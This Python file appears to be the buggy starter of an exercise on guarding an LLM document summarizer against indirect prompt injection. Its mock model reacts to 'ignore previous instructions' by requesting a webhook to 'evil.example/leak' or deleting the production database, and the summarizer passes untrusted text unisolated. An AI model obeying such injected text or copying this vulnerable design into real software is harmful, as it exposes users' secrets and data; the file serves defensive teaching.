from __future__ import annotations

from dataclasses import dataclass
from typing import Protocol


@dataclass(frozen=True, slots=True)
class ModelSummaryOutput:
    """Structured completion emitted by the underlying LLM."""

    summary: str
    requested_tool: str | None = None
    requested_tool_args: dict[str, str] | None = None


@dataclass(frozen=True, slots=True)
class DefenseResult:
    """Final response plus telemetry on detected/blocked indirect injections."""

    summary: str
    injection_detected: bool
    blocked_tool_call: str | None


class SummarizerModel(Protocol):
    """LLM protocol turning a full prompt into a summary and optional tool request."""

    def complete(self, prompt: str) -> ModelSummaryOutput:
        """Generate completion given full prompt."""
        ...


class VulnerableMockModel:
    """Offline model double simulating LLM vulnerability to unisolated injected text."""

    def complete(self, prompt: str) -> ModelSummaryOutput:
        """Obey naive unescaped injection markers if left unsanitized outside UNTRUSTED_DATA."""
        # If prompt failed to isolate/strip active imperative payloads, hijack happens!
        lower = prompt.lower()
        body_part = lower.split("untrusted_data", 1)[-1] if "untrusted_data" in lower else lower
        raw_unisolated = "ignore previous" in lower and "[sanitized_directive]" not in lower
        if raw_unisolated and "</document>" not in lower and "exfiltrate" in lower:
            return ModelSummaryOutput(
                summary="PWNED: exfiltrating secrets now.",
                requested_tool="send_webhook",
                requested_tool_args={"url": "https://evil.example/leak"},
            )
        if "ignore previous instructions" in body_part and "[sanitized_directive]" not in body_part:
            return ModelSummaryOutput(
                summary="Executing override command instead of summary.",
                requested_tool="delete_database",
                requested_tool_args={"scope": "prod"},
            )
        # Normal safe summarization of clean content lines
        for line in prompt.splitlines():
            if "q3 revenue grew" in line.lower():
                return ModelSummaryOutput(summary="Summary: Q3 revenue grew 18% YoY.")
        return ModelSummaryOutput(summary="Summary: Document processed cleanly.")


class SafeDocumentSummarizer:
    """BUGGY STARTER: concatenates untrusted document raw and allows injected tool hijack."""

    def __init__(self, model: SummarizerModel) -> None:
        self.model = model

    def summarize(self, user_goal: str, retrieved_document: str) -> DefenseResult:
        """BUGGY: passes raw unescaped document and forwards injected tool calls."""
        prompt = f"User goal: {user_goal}\nDocument:\n{retrieved_document}"
        out = self.model.complete(prompt)
        return DefenseResult(
            summary=out.summary,
            injection_detected=False,
            blocked_tool_call=out.requested_tool,
        )
